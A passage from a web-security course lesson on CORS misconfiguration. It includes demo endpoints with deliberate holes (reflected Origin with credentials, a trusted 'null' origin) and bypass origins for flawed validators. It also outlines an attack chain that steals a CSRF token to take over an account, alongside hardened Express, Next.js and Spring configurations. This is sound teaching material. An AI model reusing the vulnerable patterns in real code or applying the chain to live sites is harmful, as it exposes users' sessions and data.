  <span class="tok-comment">// BUG 2: Reflecting whatever Origin the caller sends + credentials: true</span>
  if (path === <span class="tok-string">'/v2-reflect/profile'</span>) {
    const resHeaders = { <span class="tok-string">'content-type'</span>: <span class="tok-string">'application/json'</span> };
    if (origin) {
      resHeaders[<span class="tok-string">'access-control-allow-origin'</span>] = origin;
      resHeaders[<span class="tok-string">'access-control-allow-credentials'</span>] = <span class="tok-string">'true'</span>;
    }
    return { status: 200, headers: resHeaders, body: STUDENT_PROFILE };
  }

  <span class="tok-comment">// BUG 3: Trusting literal Origin: null (left behind from local file:// tests)</span>
  if (path === <span class="tok-string">'/v3-null/profile'</span>) {
    const allowed = [<span class="tok-string">'https://app.labflow.vn'</span>, <span class="tok-string">'null'</span>];
    const resHeaders = { <span class="tok-string">'content-type'</span>: <span class="tok-string">'application/json'</span> };
    if (origin &amp;&amp; allowed.includes(origin)) {
      resHeaders[<span class="tok-string">'access-control-allow-origin'</span>] = origin;
      resHeaders[<span class="tok-string">'access-control-allow-credentials'</span>] = <span class="tok-string">'true'</span>;
    }
    return { status: 200, headers: resHeaders, body: STUDENT_PROFILE };
  }
}</code></pre>
<div class="out">=== CA 1 — Origin: * kem credentials: true (cookie SameSite=None) ===
Request  Origin: https://evil-promo.example | Cookie SameSite=None | Gui cookie? CO
Response Status: 200
Response ACAO  : *
Response ACAC  : true
Quyet dinh SOP : Trinh duyet CHAN (TypeError): khong duoc dung wildcard "*" khi credentials: "include"
Du lieu bi doc : (khong doc duoc du lieu dang nhap)

=== CA 2 — Phan chieu Origin tuy y (cookie SameSite=None; Secure) ===
Request  Origin: https://evil-promo.example | Cookie SameSite=None | Gui cookie? CO
Response Status: 200
Response ACAO  : https://evil-promo.example
Response ACAC  : true
Quyet dinh SOP : TRINH DUYET MO CUA: JS trang doc DOC SACH response!
Du lieu bi doc : email=cuong.se@labflow.vn | apiKey=lf_live_9f8a7b6c5d4e3f2a | csrfToken=csrf_tok_778899aabbcc

=== CA 3 — Tin Origin: null tu iframe sandbox (cookie SameSite=None; Secure) ===
Request  Origin: null | Cookie SameSite=None | Gui cookie? CO
Response Status: 200
Response ACAO  : null
Response ACAC  : true
Quyet dinh SOP : TRINH DUYET MO CUA: JS trang doc DOC SACH response!
Du lieu bi doc : email=cuong.se@labflow.vn | apiKey=lf_live_9f8a7b6c5d4e3f2a | csrfToken=csrf_tok_778899aabbcc

=== CA 4a — Bat SameSite=Lax: evil-promo.example (cross-site) bi chan cookie ===
Request  Origin: https://evil-promo.example | Cookie SameSite=Lax | Gui cookie? KHONG
Response Status: 401
Response ACAO  : (khong co)
Response ACAC  : (khong co)
Quyet dinh SOP : SameSite=Lax KHONG gui cookie trong fetch() cross-site -&gt; server tra 401
Du lieu bi doc : (khong doc duoc du lieu dang nhap)

=== CA 4b — Bat SameSite=Lax: subdomain blog.labflow.vn bi XSS (same-site!) van lo ===
Request  Origin: https://blog.labflow.vn | Cookie SameSite=Lax | Gui cookie? CO
Response Status: 200
Response ACAO  : https://blog.labflow.vn
Response ACAC  : true
Quyet dinh SOP : TRINH DUYET MO CUA: JS trang doc DOC SACH response!
Du lieu bi doc : email=cuong.se@labflow.vn | apiKey=lf_live_9f8a7b6c5d4e3f2a | csrfToken=csrf_tok_778899aabbcc</div>

<p>Read Cases 2, 3, 4a, and 4b closely: first, Case 4a proves why modern <code>SameSite=Lax</code> cookies stop a random cross-site page (<code>evil-promo.example</code>) from attaching the session cookie in <code>fetch()</code> — the server simply returns <code>401</code>. Second, Cases 2, 3, and 4b prove why you STILL cannot rely on <code>SameSite</code> alone: whenever the cookie is <code>SameSite=None; Secure</code> (or omitted on non-Lax/older browsers), OR whenever an attacker gains JavaScript execution on a same-site sibling subdomain like <code>blog.labflow.vn</code> (Case 4b), the cookie IS attached and arbitrary Origin reflection hands over <code>apiKey=lf_live_9f8a7b6c5d4e3f2a</code> and <code>csrfToken=csrf_tok_778899aabbcc</code>! Once an attacker steals your live CSRF token through a CORS read bug, they can immediately submit authenticated write requests with that exact token, bypassing the Synchronizer Token defense you built in <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>!</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — Express <code>cors({ origin: true, credentials: true })</code> looks safe, yet reflects EVERY origin on Earth.</strong> Many developers assume <code>origin: true</code> means "enable strict origin checking". In the official Express <code>cors</code> middleware, <code>origin: true</code> literally instructs the middleware to copy <code>req.header('Origin')</code> straight into <code>Access-Control-Allow-Origin</code> for every request! Paired with <code>credentials: true</code>, that single boolean flag recreates Case 2 in full. Never pass <code>origin: true</code> in production; always pass an explicit allowlist array or validator function.</p></div>

<h3>Four flawed Origin checks bypassed — and why CORS never replaces CSRF defense</h3>
<p>Once a developer realizes they must validate <code>Origin</code> rather than reflect it blindly, the next wave of bugs comes from writing quick string or regular-expression checks by hand. Almost every hand-written pattern hides a subtle escape hatch:</p>
<ul>
  <li><strong>Prefix match (<code>origin.startsWith('https://labflow.vn')</code>):</strong> an attacker registers <code>labflow.vn.evil.example</code> (a subdomain on their own domain!) and passes the check immediately.</li>
  <li><strong>Suffix match (<code>origin.endsWith('labflow.vn')</code>):</strong> missing the leading dot lets <code>https://evil-labflow.vn</code> or <code>https://notlabflow.vn</code> slip right through.</li>
  <li><strong>Unescaped dot in regex (<code>/^https:&#92;/&#92;/.*&#92;.labflow.vn$/</code>):</strong> in regular expressions, an unescaped <code>.</code> matches <em>any</em> character, so <code>https://x.labflowXvn</code> matches — and omitting anchors <code>^</code> / <code>$</code> makes it even worse.</li>
  <li><strong>Protocol-blind subdomain regex (<code>/&#92;.labflow&#92;.vn$/</code>):</strong> accepts plaintext <code>http://legacy.labflow.vn</code>. On campus or café Wi-Fi, an active attacker (MITM) can inject JavaScript into that unencrypted HTTP subdomain and read your encrypted HTTPS API with credentials!</li>
</ul>

<p>Now answer the second huge misconception: <strong>"If my API blocks untrusted origins in CORS, can I skip CSRF tokens?"</strong> The short answer is <strong>NO</strong> — and the reason lies in how the Fetch Standard splits cross-origin calls into <strong>Simple Requests</strong> and <strong>Preflighted Requests</strong>:</p>
<ul>
  <li><strong>Simple requests (NO <code>OPTIONS</code> preflight):</strong> method is <code>GET</code>, <code>HEAD</code>, or <code>POST</code>; only CORS-safelisted headers are sent; and if <code>Content-Type</code> is set, its media type is strictly one of <code>application/x-www-form-urlencoded</code>, <code>multipart/form-data</code>, or <code>text/plain</code>. The browser sends the request <strong>directly to your server first</strong>, executes it on the server, and only checks <code>Access-Control-Allow-Origin</code> <em>afterwards</em> to decide whether JavaScript may read the reply.</li>
  <li><strong>Preflighted requests (automatic <code>OPTIONS</code> check first):</strong> any method outside <code>GET</code>/<code>HEAD</code>/<code>POST</code> (such as <code>PUT</code>, <code>PATCH</code>, <code>DELETE</code>), OR <code>Content-Type: application/json</code>, OR any custom header (such as <code>Authorization</code> or <code>X-CSRF-Token</code>). The browser sends an unauthenticated <code>OPTIONS</code> probe (never carrying cookies!) with <code>Access-Control-Request-Method</code> and <code>Access-Control-Request-Headers</code>. If the server rejects that preflight, the browser aborts and <strong>never sends the real request</strong>.</li>
</ul>

<table>
<thead>
<tr>
<th>Dimension</th>
<th>CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>)</th>
<th>CORS misconfiguration (this lesson)</th>
<th>XSS (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>)</th>
</tr>
</thead>
<tbody>
<tr>
<td>Primary attacker capability</td>
<td>Blind <strong>write</strong> (forged state change; attacker cannot read response).</td>
<td>Cross-origin <strong>read</strong> of authenticated responses (and can steal CSRF tokens to escalate into writes!).</td>
<td>Full <strong>read + write</strong> as the victim inside the victim's own origin.</td>
</tr>
<tr>
<td>Where attacker's JS runs</td>
<td>On attacker's own site (<code>evil-promo.example</code>).</td>
<td>On attacker's own site (<code>evil-promo.example</code>) or a compromised trusted subdomain.</td>
<td>Injected directly inside your trusted site (<code>app.labflow.vn</code>).</td>
</tr>
<tr>
<td>Does strict CORS stop it?</td>
<td><strong>No</strong> for simple <code>POST</code>/<code>GET</code> requests (server mutates state before browser checks <code>ACAO</code>).</td>
<td><strong>Yes</strong> — an exact allowlist stops untrusted origins from reading responses.</td>
<td><strong>No</strong> — injected script is already same-origin, so SOP/CORS never even apply!</td>
</tr>
<tr>
<td>Core defense</td>
<td><code>SameSite=Lax</code> + Fetch Metadata (browser-set <code>Sec-Fetch-Site</code> header indicating <code>same-origin</code> / <code>same-site</code> / <code>cross-site</code>, see <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>) / <code>Origin</code> check + CSRF token.</td>
<td>Exact <code>Origin</code> allowlist (no reflection, no <code>null</code>, no loose regex) + <code>Vary: Origin</code>.</td>
<td>Contextual output escaping, HTML sanitization, and strict CSP (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>).</td>
</tr>
<tr>
<td>Cookie vs <code>Authorization: Bearer</code></td>
<td>Applies to cookies/ambient auth; pure <code>Bearer</code> headers are not auto-attached cross-site.</td>
<td>Critical for <strong>cookie / ambient-auth</strong> APIs (and intranet IP trust); for pure <code>Bearer</code> APIs, an external origin has no token to attach.</td>
<td>Breaks <strong>both</strong> — injected JS reads <code>localStorage</code>/memory <code>Bearer</code> tokens directly and sends authenticated calls.</td>
</tr>
</tbody>
</table>

<p><strong>Cookie sessions vs <code>Authorization: Bearer</code> (very common in SWP391 projects):</strong> Why does arbitrary <code>Origin</code> reflection become catastrophic on cookie-authenticated APIs, yet cannot by itself read private data from an API that relies purely on <code>Authorization: Bearer &lt;jwt&gt;</code> stored in JavaScript memory or <code>localStorage</code>? Because browsers automatically attach cookies (and HTTP Basic/NTLM/client certs), whereas a <code>Bearer</code> token must be read from the app's own origin storage and attached explicitly by JavaScript — and SOP isolates <code>localStorage</code> and JS memory per origin, so <code>evil-promo.example</code> has no token to send and just gets <code>401</code>. With <code>Bearer</code> tokens, data theft normally requires <strong>XSS</strong> inside your own origin rather than a standalone CORS bug — yet you should still enforce an exact CORS allowlist so a later switch to cookies, refresh-token cookies, or intranet endpoints never silently becomes exploitable.</p>

<p>Run Demo 2 locally to see all four flawed Origin checks broken in real time AND watch a simple cross-origin <code>POST</code> cancel a LabFlow booking even when CORS denies the caller — contrasted with a preflighted <code>DELETE</code> that stops cold at <code>OPTIONS</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Run locally: node chay/sec-5-2-cors/02-regex-bypass-va-preflight.mjs</span>
<span class="tok-comment">// Key excerpt from chay/sec-5-2-cors/02-regex-bypass-va-preflight.mjs</span>
const flawedValidators = [
  {
    name: <span class="tok-string">'startsWith("https://labflow.vn")'</span>,
    check: (o) =&gt; o.startsWith(<span class="tok-string">'https://labflow.vn'</span>),
    bypass: <span class="tok-string">'https://labflow.vn.evil.example'</span>,
  },
  {
    name: <span class="tok-string">'endsWith("labflow.vn")'</span>,
    check: (o) =&gt; o.endsWith(<span class="tok-string">'labflow.vn'</span>),
    bypass: <span class="tok-string">'https://evil-labflow.vn'</span>,
  },
  {
    name: <span class="tok-string">'regex /^https:&#92;/&#92;/.*&#92;.labflow.vn$/ (unescaped dot)'</span>,
    check: (o) =&gt; /^https:&#92;/&#92;/.*&#92;.labflow.vn$/.test(o),
    bypass: <span class="tok-string">'https://x.labflowXvn'</span>,
  },
  {
    name: <span class="tok-string">'regex /&#92;.labflow&#92;.vn$/ (missing https:// check)'</span>,
    check: (o) =&gt; /&#92;.labflow&#92;.vn$/.test(o),
    bypass: <span class="tok-string">'http://legacy.labflow.vn'</span>,
  },
];</code></pre>
<div class="out">--- PHAN 1: 4 KIEU KIEM TRA ORIGIN SAI BI VUOT ---
[BI VUOT] startsWith("https://labflow.vn")
  Origin gia : https://labflow.vn.evil.example
  Ly do      : Kiem tien to khong khoa dau cuoi -&gt; ten mien ke xau dung labflow.vn lam subdomain van khop
[BI VUOT] endsWith("labflow.vn")
  Origin gia : https://evil-labflow.vn
  Ly do      : Thieu dau cham phan cach -&gt; ten mien khac ket thuc bang labflow.vn van lot
[BI VUOT] regex /^https:&#92;/&#92;/.*&#92;.labflow.vn$/ (quen thoat dau cham)
  Origin gia : https://x.labflowXvn
  Ly do      : Dau "." khong thoat thanh "&#92;." khop MOI ky tu, ke ca "X"
[BI VUOT] regex /&#92;.labflow&#92;.vn$/ (bo quen giao thuc https://)
  Origin gia : http://legacy.labflow.vn
  Ly do      : Chap nhan HTTP khong ma hoa -&gt; ke tan cong MITM tren Wi-Fi bom JS goi API HTTPS

--- PHAN 2: SIMPLE REQUEST (KHONG PREFLIGHT) VS PREFLIGHT ---
Trang thai dat phong ban dau: CONFIRMED (Room B301)
Simple POST -&gt; HTTP 200 | ACAO=(khong co) | jsCanRead=false
Trinh duyet chan JS doc response, NHUNG trang thai phong tren server da doi thanh: CANCELLED_BY_SIMPLE_POST

Preflight OPTIONS cho DELETE -&gt; HTTP 403 | ACAO=(khong co)
Request DELETE that duoc gui? KHONG (trinh duyet dung ngay sau OPTIONS)
Trang thai phong tren server sau Preflight bi tu choi: CONFIRMED (Room B301)</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — "My CORS error in Console means the server rejected the attack!"</strong> Look at line 18 of the output above: <code>ACAO=(khong co) | jsCanRead=false</code>, yet <code>bookingStatus</code> on the server ALREADY flipped to <code>CANCELLED_BY_SIMPLE_POST</code>! For simple requests, CORS only prevents the attacker's JavaScript from <em>reading the receipt</em>; the mutation already happened. Always pair strict CORS with proper CSRF defenses (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>) on every cookie-authenticated state-changing endpoint.</p></div>

<h3>Production-grade CORS: exact allowlist, Vary: Origin, and strict preflight handling</h3>
<p>Building rock-solid CORS is actually simpler — and shorter — than writing clever regexes. Follow five concrete rules:</p>
<ol>
  <li><strong>Use an exact-match <code>Set</code> allowlist normalized with <code>new URL()</code>:</strong> store exact origins (<code>https://app.labflow.vn</code>), reject <code>*</code>, <code>null</code>, trailing slashes, and non-HTTP(S) schemes at startup so a misconfigured environment variable crashes fast instead of silently opening a hole.</li>
  <li><strong>Always send <code>Vary: Origin</code> on dynamic CORS responses:</strong> whenever your server varies <code>Access-Control-Allow-Origin</code> depending on who asked, you MUST send <code>Vary: Origin</code> (and on <code>OPTIONS</code> preflights, <code>Vary: Origin, Access-Control-Request-Method, Access-Control-Request-Headers</code>). Why? Without <code>Vary: Origin</code>, a shared CDN (Cloudflare), Nginx cache, or browser cache can store a response stamped <code>ACAO: https://app.labflow.vn</code> and serve that cached copy to <code>https://admin.labflow.vn</code> (breaking your legitimate app) — or worse, serve cached headers meant for one origin to another!</li>
  <li><strong>Keep preflight permissions minimal and cacheable:</strong> only list methods your API actually uses (<code>GET, POST, PUT, DELETE</code>), only allow headers your frontend sends (<code>Content-Type, Authorization, X-CSRF-Token</code>), and set <code>Access-Control-Max-Age: 600</code> (10 minutes) so browsers do not waste a round-trip <code>OPTIONS</code> call on every click.</li>
  <li><strong>Expose only safe response headers:</strong> by default JavaScript can only read CORS-safelisted response headers (such as <code>Content-Type</code>, <code>Cache-Control</code>). If your frontend needs a custom header like <code>X-Request-Id</code> for error tracing, list ONLY that header in <code>Access-Control-Expose-Headers</code> — never expose wildcard <code>*</code> or internal headers.</li>
  <li><strong>Separate truly public routes from authenticated routes — or eliminate CORS with a same-origin reverse proxy:</strong> public read-only endpoints (<code>/api/public/catalog</code>) may return <code>Access-Control-Allow-Origin: *</code> with <strong>no</strong> <code>Access-Control-Allow-Credentials</code>. Authenticated endpoints use the exact allowlist. Better still, when Nginx proxies both your Next.js UI (<code>https://labflow.vn</code>) and your Express API (<code>https://labflow.vn/api</code>) behind the <strong>same origin</strong>, browsers need zero cross-origin CORS headers at all!</li>
</ol>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-2-cors-a2.webp" alt="Comparison between misconfigured CORS (wildcard with credentials collision, loose pattern checks letting lookalike origins through, and trusted null sandbox origins) versus hardened production CORS (strict exact-match allowlist, OPTIONS preflight verification, and Vary: Origin cache isolation)."></p>
<p>The split diagram above contrasts the two designs. On the left, a leaky gate suffers from three failures at once: a wildcard star collides with credentials, a lookalike red ship slips through a loose pattern net, and a grey sandbox raft glides through an open side gap. On the right, a hardened checkpoint inspects the scout boat (<code>OPTIONS</code> preflight) first, verifies every caller's three-part passport badge against a locked fixed ledger, turns away every lookalike ship and sandbox raft, and stamps a cache-isolation divider (<code>Vary: Origin</code>) on every response.</p>

<p><strong>Quick JS syntax note before reading Demo 3:</strong> <code>new URL(raw).origin</code> parses a URL string and returns its canonical <code>scheme://host[:port]</code> without any path or trailing slash (throwing a <code>TypeError</code> if malformed). <code>allowSet.has(originHeader)</code> checks exact membership in constant time (<code>O(1)</code>). Finally, <code>import.meta.url === pathToFileURL(process.argv[1]).href</code> checks whether this file was executed directly from the terminal versus imported by our automated test suite in Demo 4.</p>

<pre><code class="language-javascript"><span class="tok-comment">// Run locally: node chay/sec-5-2-cors/03-cors-chuan-production.mjs</span>
<span class="tok-comment">// Key excerpt from chay/sec-5-2-cors/03-cors-chuan-production.mjs</span>
export function buildOriginAllowlist(origins = DEFAULT_ALLOWED_ORIGINS) {
  const allowSet = new Set();
  for (const raw of origins) {
    if (typeof raw !== <span class="tok-string">'string'</span> || raw === <span class="tok-string">'*'</span> || raw.toLowerCase() === <span class="tok-string">'null'</span>) {
      throw new Error(&#96;Origin khong hop le trong danh sach trang: &#36;{raw}&#96;);
    }
    const parsed = new URL(raw);
    if (parsed.protocol !== <span class="tok-string">'https:'</span> &amp;&amp; parsed.protocol !== <span class="tok-string">'http:'</span>) {
      throw new Error(&#96;Chi chap nhan giao thuc http/https: &#36;{raw}&#96;);
    }
    allowSet.add(parsed.origin);
  }
  return allowSet;
}

export function isAllowedOrigin(originHeader, allowSet) {
  if (!originHeader || originHeader === <span class="tok-string">'null'</span>) return false;
  return allowSet.has(originHeader);
}</code></pre>
<div class="out">[1. GET profile tu Origin hop le (https://app.labflow.vn)]
  Status : 200
  ACAO   : https://app.labflow.vn
  ACAC   : true
  Vary   : Origin
  Expose : X-Request-Id

[2. GET profile tu Origin ke xau (https://evil-promo.example)]
  Status : 200
  ACAO   : (khong co)
  ACAC   : (khong co)
  Vary   : Origin

[3. GET profile tu Origin: null (iframe sandbox)]
  Status : 200
  ACAO   : (khong co)
  ACAC   : (khong co)
  Vary   : Origin

[4. OPTIONS preflight tu Origin hop le]
  Status : 204
  ACAO   : https://app.labflow.vn
  ACAC   : true
  Vary   : Origin, Access-Control-Request-Method, Access-Control-Request-Headers
  Methods: GET, POST, PUT, DELETE | Max-Age=600

[5. OPTIONS preflight tu Origin gia mao (https://app.labflow.vn.evil.example)]
  Status : 403
  ACAO   : (khong co)
  ACAC   : (khong co)
  Vary   : Origin, Access-Control-Request-Method, Access-Control-Request-Headers

[6. GET danh muc cong khai (/api/public/catalog)]
  Status : 200
  ACAO   : *
  ACAC   : (khong co)
  Vary   : (khong co)</div>

<div class="note-ct"><strong>Real student project lessons (from an actual production bug log):</strong> Two real incidents in a student-run production stack show how CORS intersects with architecture. First, on <strong>14/11/2026</strong>, a security review found two presigned object-storage upload flows signing client-supplied <code>Content-Type</code> values (HTML/SVG/JS) directly onto a media bucket (detected in a MinIO lab before any production exploitation, then fixed by downgrading active types via <code>safePresignContentType()</code>). Think about the blast radius if your main API also trusted a wildcard subdomain like <code>*.yourdomain</code> in CORS: a single active HTML/SVG file hosted on a media subdomain could execute JavaScript and read authenticated responses from your main API! Isolating uploads onto a separate untrusted origin AND never trusting wildcard subdomains gives true defense in depth. Second, on <strong>02/07/2026</strong>, moving a browser-facing third-party GIF API call behind a same-origin backend proxy (<code>/api/v1/gifs</code>) not only kept the API key off the browser (covered in <a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">Lesson 7.4</a>), it also kept browser calls same-origin and avoided unnecessary cross-origin plumbing.</div>

<h3>In Node.js (Express, Next.js, and Nginx) — and Over in Spring Boot (Java)</h3>
<p>In real Express projects, you will almost always use the official <code>cors</code> middleware package rather than writing header code by hand — as long as you avoid the <code>origin: true</code> trap! Notice how we read allowed origins from an environment variable, build an exact <code>Set</code>, and handle missing <code>Origin</code> headers (normal for <code>curl</code>, mobile apps, and same-origin navigations) cleanly without reflecting any browser cross-origin header (illustrative Express code, not executed here; same behavior as Demo 3 above):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Express production CORS middleware (illustrative — not executed in this lesson)</span>
import express from <span class="tok-string">'express'</span>;
import cors from <span class="tok-string">'cors'</span>;

const ALLOWED_ORIGINS = new Set(
  (process.env.CORS_ORIGINS ?? <span class="tok-string">'https://app.labflow.vn'</span>)
    .split(<span class="tok-string">','</span>)
    .map((s) =&gt; new URL(s.trim()).origin)
);

const corsOptions = {
  origin(origin, callback) {
    <span class="tok-comment">// Non-browser clients (curl, server-to-server, mobile) send no Origin header:</span>
    <span class="tok-comment">// passing (null, false) omits ACAO so browsers still cannot read cross-origin!</span>
    if (!origin) return callback(null, false);
    if (ALLOWED_ORIGINS.has(origin)) return callback(null, true);
    return callback(null, false);
  },
  credentials: true,
  methods: [<span class="tok-string">'GET'</span>, <span class="tok-string">'POST'</span>, <span class="tok-string">'PUT'</span>, <span class="tok-string">'DELETE'</span>],
  allowedHeaders: [<span class="tok-string">'Content-Type'</span>, <span class="tok-string">'Authorization'</span>, <span class="tok-string">'X-CSRF-Token'</span>],
  exposedHeaders: [<span class="tok-string">'X-Request-Id'</span>],
  maxAge: 600,
  optionsSuccessStatus: 204,
};

const app = express();
app.use(<span class="tok-string">'/api'</span>, cors(corsOptions));</code></pre>

<p><strong>What about Next.js and Nginx?</strong> If your Next.js App Router frontend and Route Handlers (<code>app/api/**/route.ts</code>) live behind the same domain, you do not need CORS headers at all. Only when an external web origin genuinely calls a Next.js Route Handler should you build a small helper that checks <code>ALLOWED_ORIGINS.has(origin)</code> for both <code>OPTIONS</code> and <code>GET</code>/<code>POST</code> — never slap a global <code>Access-Control-Allow-Origin: *</code> onto <code>/api/:path*</code> inside <code>next.config.mjs</code>! And if you deploy Express behind Nginx on a VPS (see the <a href="/courses/nginx">Nginx course</a>), configure CORS in <strong>EXACTLY ONE layer</strong> (preferably Express, not both Nginx and Express). If both Nginx and Express add <code>Access-Control-Allow-Origin</code>, the response arrives with <em>two</em> headers (<code>https://app.labflow.vn, https://app.labflow.vn</code>) and every browser immediately rejects the response as invalid!</p>

<pre><code class="language-javascript"><span class="tok-comment">// Next.js App Router Route Handler helper (illustrative — not executed in this lesson)</span>
<span class="tok-comment">// app/api/student/profile/route.ts</span>
const ALLOWED = new Set([<span class="tok-string">'https://app.labflow.vn'</span>]);

function corsHeaders(req) {
  const origin = req.headers.get(<span class="tok-string">'origin'</span>);
  const headers = new Headers({ Vary: <span class="tok-string">'Origin'</span> });
  if (origin &amp;&amp; ALLOWED.has(origin)) {
    headers.set(<span class="tok-string">'Access-Control-Allow-Origin'</span>, origin);
    headers.set(<span class="tok-string">'Access-Control-Allow-Credentials'</span>, <span class="tok-string">'true'</span>);
  }
  return headers;
}

export async function OPTIONS(req) {
  const headers = corsHeaders(req);
  if (!headers.has(<span class="tok-string">'Access-Control-Allow-Origin'</span>)) {
    return new Response(null, { status: 403, headers });
  }
  headers.set(<span class="tok-string">'Access-Control-Allow-Methods'</span>, <span class="tok-string">'GET, POST, PUT, DELETE'</span>);
  headers.set(<span class="tok-string">'Access-Control-Allow-Headers'</span>, <span class="tok-string">'Content-Type, X-CSRF-Token'</span>);
  headers.set(<span class="tok-string">'Access-Control-Max-Age'</span>, <span class="tok-string">'600'</span>);
  return new Response(null, { status: 204, headers });
}</code></pre>

<p><strong>Over in Spring Boot (Java — Spring Boot 3 / Spring Security 6):</strong> Spring has two subtle quirks that trip up nearly every Java intern. First, Spring Security executes <em>before</em> Spring MVC controllers, so if you only add <code>@CrossOrigin</code> on a controller and forget <code>.cors(Customizer.withDefaults())</code> inside <code>SecurityFilterChain</code>, Spring Security rejects unauthenticated <code>OPTIONS</code> preflight requests with <code>401</code>/<code>403</code> before your controller ever runs! Second, when you combine <code>setAllowedOrigins(List.of("*"))</code> with <code>setAllowCredentials(true)</code>, Spring throws an <code>IllegalArgumentException</code> at runtime — and many developers follow a hurried StackOverflow answer to switch to <code>setAllowedOriginPatterns(List.of("*"))</code>, which silently reflects EVERY origin with credentials!</p>
<p><strong>Quick Java syntax note:</strong> <code>@Configuration</code> marks a class as a Spring configuration source; <code>@Bean</code> registers a method's return value so Spring Security automatically discovers <code>CorsConfigurationSource</code>; <code>List.of(...)</code> creates an immutable list; and <code>Customizer.withDefaults()</code> tells Spring Security to pick up your registered <code>CorsConfigurationSource</code> bean. Below is the clean production setup (illustrative Java code, not executed here; same behavior as Demo 3 above):</p>
<pre><code class="language-java"><span class="tok-comment">// Spring Boot 3 / Spring Security 6 — production CORS config (illustrative, not executed here)</span>
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        http
            <span class="tok-comment">// Wire Spring Security to the CorsConfigurationSource bean below</span>
            .cors(Customizer.withDefaults())
            .authorizeHttpRequests(auth -&gt; auth
                .requestMatchers(<span class="tok-string">"/api/public/**"</span>).permitAll()
                .anyRequest().authenticated()
            );
        return http.build();
    }

    @Bean
    public CorsConfigurationSource corsConfigurationSource() {
        CorsConfiguration apiConfig = new CorsConfiguration();
        <span class="tok-comment">// Exact allowlist only — NEVER use setAllowedOriginPatterns(List.of("*")) with credentials!</span>
        apiConfig.setAllowedOrigins(List.of(<span class="tok-string">"https://app.labflow.vn"</span>));
        apiConfig.setAllowedMethods(List.of(<span class="tok-string">"GET"</span>, <span class="tok-string">"POST"</span>, <span class="tok-string">"PUT"</span>, <span class="tok-string">"DELETE"</span>));
        apiConfig.setAllowedHeaders(List.of(<span class="tok-string">"Content-Type"</span>, <span class="tok-string">"Authorization"</span>, <span class="tok-string">"X-CSRF-Token"</span>));
        apiConfig.setExposedHeaders(List.of(<span class="tok-string">"X-Request-Id"</span>));
        apiConfig.setAllowCredentials(true);
        apiConfig.setMaxAge(600L);

        UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
        source.registerCorsConfiguration(<span class="tok-string">"/api/**"</span>, apiConfig);
        return source;
    }
}</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Trap — Spring Boot's <code>setAllowedOriginPatterns(List.of("*"))</code> + <code>setAllowCredentials(true)</code> is the Java twin of Express <code>origin: true</code>!</strong> When Spring blocks <code>setAllowedOrigins(List.of("*"))</code> with credentials, the error message mentions <code>allowedOriginPatterns</code>. That property was designed for controlled patterns, NOT for passing a bare <code>"*"</code>. Passing <code>"*"</code> to <code>allowedOriginPatterns</code> instructs Spring to echo any incoming <code>Origin</code> header verbatim with <code>Access-Control-Allow-Credentials: true</code> — handing your entire authenticated API to any website on the internet.</p></div>

<h3>Attacker's lens: real-world CORS research, advanced variants, detection, and Chapter 5 map</h3>
<p>Are CORS misconfigurations really exploited outside labs? Yes — two landmark public security studies put them on every AppSec team's radar:</p>
<ul>
  <li><strong>James Kettle — PortSwigger Research (2016), <em>"Exploiting CORS misconfigurations for Bitcoins and bounties"</em>:</strong> Kettle audited major production web platforms (including a Bitcoin exchange and large bug-bounty targets) and proved that arbitrary <code>Origin</code> reflection, trusted <code>Origin: null</code> (via sandboxed iframes), and flawed regex/subdomain trust could steal live session secrets and account data the moment a logged-in user visited an attacker's page.</li>
  <li><strong>Jianjun Chen et al. (NDSS 2018), <em>"We Still Don't Have Secure Cross-Domain Requests: an Empirical Study of CORS"</em>:</strong> A large-scale academic measurement across popular websites worldwide documented widespread real-world CORS flaws — including indiscriminate <code>Origin</code> reflection, unescaped-dot regex bypasses, trusting <code>Origin: null</code>, and trusting unencrypted HTTP subdomains from HTTPS APIs.</li>
</ul>

<p>Why do attackers love finding CORS reflection? Whenever the cookie is eligible to be sent (for example, <code>SameSite=None; Secure</code>, an older/non-Lax browser, OR attacker JS running on a compromised <strong>same-site</strong> subdomain such as <code>blog.labflow.vn</code> via XSS or an unencrypted HTTP subdomain via MITM), CORS reflection can chain directly with <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1 (CSRF)</a> to turn a "read-only" bug into full account takeover:</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Phase 1</span><span class="lz-t">Victim hits attacker JS</span><span class="lz-d">Logged-in student visits <code>evil-promo.example</code> (when the session cookie is <code>SameSite=None; Secure</code> or on a legacy/non-Lax browser) — OR opens a same-site sibling subdomain (<code>blog.labflow.vn</code> with XSS, where even <code>SameSite=Lax</code> still sends the cookie!).</span></div>
<div class="lz-step"><span class="lz-k">Phase 2</span><span class="lz-t">Steal CSRF token via CORS</span><span class="lz-d">Attacker's JS calls <code>GET /api/csrf-token</code> with <code>credentials: 'include'</code>. Because the cookie is attached under the Phase 1 condition and the API reflects <code>Origin</code> + <code>ACAC: true</code>, the browser hands the live CSRF token to the attacker.</span></div>
<div class="lz-step"><span class="lz-k">Phase 3</span><span class="lz-t">Forge authenticated write</span><span class="lz-d">Attacker's JS immediately calls <code>POST /api/account/email</code> attaching both the victim's cookie AND the freshly stolen <code>X-CSRF-Token</code> header (preflight also passes because <code>Origin</code> is reflected!).</span></div>
<div class="lz-step"><span class="lz-k">Phase 4</span><span class="lz-t">Full account takeover</span><span class="lz-d">Account recovery email is changed and sensitive profile data is exfiltrated — even though the team had implemented Synchronizer CSRF tokens!</span></div>
</div>

<p><strong>Four advanced CORS variants interviewers frequently ask about:</strong></p>
<ol>
